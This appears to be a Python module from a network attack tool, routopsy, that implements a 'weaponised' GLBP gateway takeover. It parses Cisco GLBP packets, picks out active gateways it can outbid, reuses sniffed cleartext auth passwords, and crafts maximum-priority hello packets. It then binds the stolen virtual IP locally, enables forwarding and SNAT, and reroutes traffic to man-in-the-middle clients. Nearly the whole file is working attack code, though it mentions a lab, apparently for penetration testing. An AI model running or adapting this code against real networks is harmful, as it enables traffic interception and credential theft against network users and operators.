"""Gateway Load Balancing Protocol (GLBP) scan + weaponised takeover.

GLBP is Cisco-proprietary and scapy has no GLBP layer, so this module parses
and crafts GLBP on the wire by hand. GLBP runs over UDP/3222 and (for IPv4)
multicasts to 224.0.0.102.

A GLBP group elects one Active Virtual Gateway (AVG) by priority; the AVG owns
the group's virtual IP and hands out virtual MACs to the Active Virtual
Forwarders (AVFs). Winning the AVG election therefore lets an attacker own the
gateway IP that clients are configured to use. This module mirrors the HSRP
attack: advertise ourselves as the Active gateway with the maximum priority,
plumb the virtual IP locally so we answer ARP for it, enable forwarding and
SNAT, and point our own default route at the real gateway so traffic is
transparently man-in-the-middled.

Byte layouts are validated against tshark's GLBP dissector in the containerlab
GLBP lab (see playground/containerlab/glbp).
"""
from scapy.all import Ether, IP, UDP, sendp
from routopsy.state import user_var
from routopsy.state import vulnerable_glbp_packets
from routopsy.state import hsrp_config  # reuse the host forwarding/gateway state tracker
import ipaddress
import signal
import socket
import struct
import subprocess

import sys
sys.path.append("..")
from routopsy import utility
from routopsy import protocol_parser
from routopsy.protocols.glbp_packet import GLBP_PACKET

GLBP_UDP_PORT = 3222
GLBP_MCAST_V4 = '224.0.0.102'

# Virtual Gateway (AVG) election states. Confirmed against tshark's GLBP
# dissector on the lab (see WALKTHROUGH.md).
GLBP_STATE_DISABLED = 0x00
GLBP_STATE_INIT = 0x02
GLBP_STATE_LISTEN = 0x04
GLBP_STATE_SPEAK = 0x08
GLBP_STATE_STANDBY = 0x10
GLBP_STATE_ACTIVE = 0x20

# TLV types inside a GLBP PDU.
TLV_HELLO = 1
TLV_REQRESP = 2
TLV_AUTH = 3

# Cleartext ("plaintext") auth type inside a TLV_AUTH, and the fixed width of
# the password field Cisco puts on the wire.
GLBP_AUTH_PLAINTEXT = 1
GLBP_AUTH_LEN = 8

GLBP_MAX_PRIORITY = 255

# Host state restored exactly once however the attack ends (mirrors hsrp.py).
_env_prepared = False
_cleaned = False


def _glbp_payload_bytes(packet):
    """Return the raw GLBP payload (everything after the UDP header)."""
    if not packet.haslayer(UDP):
        return None
    udp = packet[UDP]
    if udp.dport != GLBP_UDP_PORT and udp.sport != GLBP_UDP_PORT:
        return None
    payload = bytes(udp.payload)
    return payload or None


def parse_glbp(data):
    """Parse a GLBP PDU (bytes after the UDP header) into a dict, or None.

    Walks the TLV chain; each TLV's length field covers the whole TLV
    including its type/length bytes.
    """
    if not data or len(data) < 12:
        return None

    result = {
        'version': data[0],
        'group': int.from_bytes(data[2:4], 'big'),
        'owner_id': ':'.join('{:02x}'.format(b) for b in data[6:12]),
        'vg_state': None,
        'priority': None,
        'hello_interval': None,
        'hold_interval': None,
        'virtual_ip': None,
        'authentication': None,
    }

    offset = 12
    while offset + 2 <= len(data):
        tlv_type = data[offset]
        tlv_len = data[offset + 1]
        if tlv_len < 2 or offset + tlv_len > len(data):
            break
        tlv = data[offset:offset + tlv_len]

        if tlv_type == TLV_HELLO and tlv_len >= 28:
            result['vg_state'] = tlv[3]
            result['priority'] = tlv[5]
            result['hello_interval'] = int.from_bytes(tlv[8:12], 'big')
            result['hold_interval'] = int.from_bytes(tlv[12:16], 'big')
            addr_type = tlv[22]
            addr_len = tlv[23]
            if addr_type == 1 and addr_len == 4:
                result['virtual_ip'] = socket.inet_ntoa(tlv[24:28])
        elif tlv_type == TLV_AUTH and tlv_len > 4:
            # Plaintext auth carries the password as a null-padded string.
            auth_type = tlv[2]
            if auth_type == 1:  # cleartext
                result['authentication'] = tlv[4:tlv_len].split(b'\x00')[0].decode(
                    'utf-8', 'ignore') or None
            else:
                # MD5 / unknown auth: mark present but non-cleartext.
                result['authentication'] = '<md5>'

        offset += tlv_len

    return result


def detect_if_vulnerable(packet):
    """True when the packet is a GLBP Active gateway we can take over."""
    data = _glbp_payload_bytes(packet)
    if data is None:
        return False

    parsed = parse_glbp(data)
    if not parsed or parsed['vg_state'] is None:
        return False

    # Only the Active Virtual Gateway owns the virtual IP worth stealing.
    if parsed['vg_state'] != GLBP_STATE_ACTIVE:
        return False

    # MD5 authentication we can't forge offline here; skip it.
    if parsed['authentication'] == '<md5>':
        return False

    if parsed['virtual_ip'] is None:
        return False

    # Priority < max means we can simply outbid it. At max priority we can still
    # win if our interface IP is higher than the active gateway's (GLBP breaks
    # equal priority by highest IP).
    _, source_ip, _, _ = protocol_parser.get_data_from_layer_two_and_three(packet)
    if parsed['priority'] < GLBP_MAX_PRIORITY:
        return True
    try:
        our_ip = utility.get_ip_address_from_interface(user_var.interface)
        return ipaddress.IPv4Address(our_ip) > ipaddress.IPv4Address(source_ip)
    except Exception:
        return False


def get_packet_data(packet):
    source_mac, source_ip, destination_mac, destination_ip = \
        protocol_parser.get_data_from_layer_two_and_three(packet)
    parsed = parse_glbp(_glbp_payload_bytes(packet))

    return (source_mac, source_ip, destination_mac, destination_ip,
            parsed['group'], parsed['owner_id'], parsed['vg_state'],
            parsed['priority'], parsed['hello_interval'],
            parsed['hold_interval'], parsed['virtual_ip'],
            parsed['authentication'])


def check_if_same(packet1, packet2):
    return (packet1.source_ip == packet2.source_ip and
            packet1.group == packet2.group and
            packet1.virtual_ip == packet2.virtual_ip)


def glbp_scan_start(packet):
    if _glbp_payload_bytes(packet) is None:
        return
    if not detect_if_vulnerable(packet):
        return

    new_packet = GLBP_PACKET()
    new_packet.set_data(*get_packet_data(packet), True)

    for existing in vulnerable_glbp_packets:
        if check_if_same(new_packet, existing):
            return
    vulnerable_glbp_packets.append(new_packet)


def _owner_id_bytes(interface):
    """Our interface MAC as 6 raw bytes, for the GLBP owner-id field."""
    mac = utility.get_mac_address_from_interface(interface)
    return bytes(int(octet, 16) for octet in mac.split(':'))


def build_hello_tlv(glbp_packet, priority):
    """Build the 28-byte GLBP Hello TLV advertising us as Active gateway."""
    vip = struct.pack('>I', int(ipaddress.IPv4Address(glbp_packet.virtual_ip)))
    return (
        struct.pack('B', TLV_HELLO) +          # type
        struct.pack('B', 28) +                 # length (whole TLV)
        struct.pack('B', 0) +                  # unknown
        struct.pack('B', GLBP_STATE_ACTIVE) +  # VG state
        struct.pack('B', 0) +                  # unknown
        struct.pack('B', priority) +           # priority
        struct.pack('>H', 0) +                 # unknown
        struct.pack('>I', glbp_packet.hello_interval or 3000) +
        struct.pack('>I', glbp_packet.hold_interval or 10000) +
        struct.pack('>H', 0) +                 # redirect
        struct.pack('>H', 0) +                 # timeout
        struct.pack('>H', 0) +                 # unknown
        struct.pack('B', 1) +                  # address type = IPv4
        struct.pack('B', 4) +                  # address length
        vip                                    # virtual IP
    )


def build_auth_tlv(password):
    """Build a cleartext-auth TLV carrying `password`.

    GLBP cleartext auth is a fixed 8-byte field, so longer strings are
    truncated and shorter ones null-padded. The TLV layout (type, whole-TLV
    length, auth type, reserved, body) matches what tshark dissects and what
    parse_glbp() reads back.
    """
    body = password.encode('utf-8', 'ignore')[:GLBP_AUTH_LEN]
    body = body + b'\x00' * (GLBP_AUTH_LEN - len(body))
    return (
        struct.pack('B', TLV_AUTH) +            # type
        struct.pack('B', 4 + len(body)) +       # length (whole TLV)
        struct.pack('B', GLBP_AUTH_PLAINTEXT) + # auth type = cleartext
        struct.pack('B', 0) +                   # reserved
        body
    )


def glbp_auth_password(glbp_packet):
    """The cleartext auth string to echo back in our advert, or None.

    An explicit --password wins; otherwise fall back to the string we sniffed
    from the real Active gateway. '<md5>' is never a usable cleartext string
    (and MD5 groups are filtered out at scan time anyway), so it yields None.
    """
    password = user_var.password or glbp_packet.authentication
    if not password or password == '<md5>':
        return None
    return password


def build_payload(glbp_packet, priority):
    """Build a full GLBP PDU (header + hello TLV, plus a cleartext-auth TLV
    when the group authenticates and we have a password to present)."""
    header = (
        struct.pack('B', 1) +                       # version
        struct.pack('B', 0) +                       # unknown
        struct.pack('>H', glbp_packet.group) +      # group
        struct.pack('>H', 0) +                      # unknown
        _owner_id_bytes(user_var.interface)         # owner id (our MAC)
    )
    pdu = header + build_hello_tlv(glbp_packet, priority)

    password = glbp_auth_password(glbp_packet)
    if password:
        pdu += build_auth_tlv(password)
    return pdu


def payload_glbp_packet(glbp_packet):
    priority = glbp_packet.priority
    if priority < GLBP_MAX_PRIORITY:
        priority = GLBP_MAX_PRIORITY

    pkt = Ether(dst=glbp_packet.destination_mac)
    pkt = pkt / IP(src=utility.get_ip_address_from_interface(user_var.interface),
                   dst=glbp_packet.destination_ip, ttl=1)
    pkt = pkt / UDP(sport=GLBP_UDP_PORT, dport=GLBP_UDP_PORT)
    pkt = pkt / build_payload(glbp_packet, priority)
    return pkt


def prepare_environment(glbp_packet):
    global _env_prepared, _cleaned
    _env_prepared = True
    _cleaned = False

    netmask = utility.get_interface_netmask(user_var.interface)
    prefix = ipaddress.IPv4Network('0.0.0.0/{}'.format(netmask)).prefixlen

    print('Preparing environment - Adding virtual IP {} to {} (label {}:99)'.format(
        glbp_packet.virtual_ip, user_var.interface, user_var.interface))
    subprocess.Popen(['ip addr add {}/{} dev {} label {}:99'.format(
        glbp_packet.virtual_ip, prefix, user_var.interface, user_var.interface)],
        stdout=subprocess.PIPE, shell=True)

    if not hsrp_config.ipv4_forward_enabled:
        print('Preparing environment - Enabling IP forwarding')
        subprocess.Popen(['sysctl -w net.ipv4.ip_forward=1'], stdout=subprocess.PIPE, shell=True)

    hsrp_config.set_default_gateway(utility.get_default_gateway())

    print('Preparing environment - Changing the default gateway to the real gateway {}'.format(
        glbp_packet.source_ip))
    utility.edit_specific_route('0.0.0.0', utility.get_default_gateway(), '0.0.0.0', 'del')
    utility.edit_specific_route('0.0.0.0', glbp_packet.source_ip, '0.0.0.0', 'add')

    print('Preparing environment - Adding iptable rule to do source NAT on interface {}'.format(
        user_var.interface))
    utility.iptablesSNAT('insert', user_var)


def clean_up():
    global _cleaned
    if _cleaned or not _env_prepared:
        return
    _cleaned = True

    subprocess.Popen(['sudo ip -s -s neigh flush all'], stdout=subprocess.PIPE, shell=True)

    if not hsrp_config.ipv4_forward_enabled:
        print('Cleaning up environment - Disabling IP forwarding')
        subprocess.Popen(['sysctl net.ipv4.ip_forward=0'], stdout=subprocess.PIPE, shell=True)

    print('Cleaning up environment - Restoring the default gateway to {}'.format(
        hsrp_config.default_gateway))
    utility.edit_specific_route('0.0.0.0', utility.get_default_gateway(), '0.0.0.0', 'del')
    utility.edit_specific_route('0.0.0.0', hsrp_config.default_gateway, '0.0.0.0', 'add')

    print('Cleaning up environment - Removing iptable SNAT rule on interface {}'.format(
        user_var.interface))
    utility.iptablesSNAT('remove', user_var)

    print('Cleaning up environment - Removing the virtual IP (label {}:99)'.format(
        user_var.interface))
    subprocess.Popen(['ip addr flush dev {} label {}:99'.format(
        user_var.interface, user_var.interface)], stdout=subprocess.PIPE, shell=True)


def signal_cleanup_handler(signum, frame):
    print("Signal {} received. Cleaning up before exit...".format(signum))
    clean_up()
    exit(0)


def hello_interval_seconds(glbp_packet):
    """Resend gap in seconds from the group's hello interval.

    The GLBP hello interval on the wire is always in milliseconds (Cisco's
    default is 3000 ms = 3 s; the configurable msec range is 50-60000 ms), so
    we unconditionally convert ms -> s. (An earlier version only divided when
    the value was > 1000, which turned any hello <= 1000 ms into a resend gap
    of that many *seconds* -- the advert would be sent once and the real AVG
    would reclaim the role.)
    """
    return (glbp_packet.hello_interval or 3000) / 1000


def send_glbp_packet(glbp_packet, count):
    payload_packet = payload_glbp_packet(glbp_packet)
    prepare_environment(glbp_packet)

    interval = hello_interval_seconds(glbp_packet)

    try:
        if count == 1:
            sendp(payload_packet, iface=user_var.interface, loop=1, verbose=0, inter=interval)
        else:
            sendp(payload_packet, iface=user_var.interface, count=count, verbose=0, inter=interval)
    finally:
        clean_up()


def glbp_attack_start(count):
    proc = subprocess.Popen(['sysctl net.ipv4.ip_forward'], shell=True, stdout=subprocess.PIPE)
    enable_ipv4_forwarding = str(proc.stdout.read()).split('=')[1]
    if '1' in enable_ipv4_forwarding:
        hsrp_config.set_ipv4_forward_enabled(True)

    signal.signal(signal.SIGINT, signal_cleanup_handler)
    signal.signal(signal.SIGTERM, signal_cleanup_handler)
    signal.signal(signal.SIGHUP, signal_cleanup_handler)

    for v_packet in vulnerable_glbp_packets:
        if v_packet.source_ip == user_var.target:
            send_glbp_packet(v_packet, count)
